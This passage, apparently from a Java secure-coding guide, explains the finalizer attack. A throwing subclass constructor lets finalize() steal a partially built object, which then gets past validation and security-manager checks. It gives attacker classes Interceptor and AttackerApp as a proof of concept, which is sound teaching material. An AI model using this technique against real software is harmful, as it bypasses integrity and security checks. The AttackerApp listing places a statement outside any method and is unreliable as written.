When the constructor throws an exception, the garbage collector waits to grab the object reference. However, the object cannot be garbage-collected until _after_ the finalizer completes its execution. The attacker's finalizer obtains and stores a reference by using the this keyword. Consequently, the attacker can maliciously invoke any instance method on the base class by using the stolen instance reference. This attack can even bypass a check by a security manager.

```
public class Interceptor extends BankOperations {
    private static Interceptor stealInstance = null;

    public static Interceptor get() {
        try {
            new Interceptor();
        } catch (Exception ex) {/* ignore exception */}
        try {
            synchronized (Interceptor.class) {
                while (stealInstance == null) {
                    System.gc();
                    Interceptor.class.wait(10);
                }
            }
        } catch (InterruptedException ex) { return null; }
        return stealInstance;
    }

    public void finalize() {
        synchronized (Interceptor.class) {
            stealInstance = this;
            Interceptor.class.notify();
        }
        System.out.println("Stole the instance in finalize of " + this);
    }
}
```

```
public class AttackerApp { // Invoke class and gain access
    public static void main(String[] args) {
        Interceptor i = Interceptor.get(); // stolen instance

        // Can store the stolen object even though this should have printed
        // "Invalid Object!"
        Storage.store(i);

        // Now invoke any instance method of BankOperations class
        i.greet();
    }
    UserApp.main(args); // Invoke the original UserApp
}
```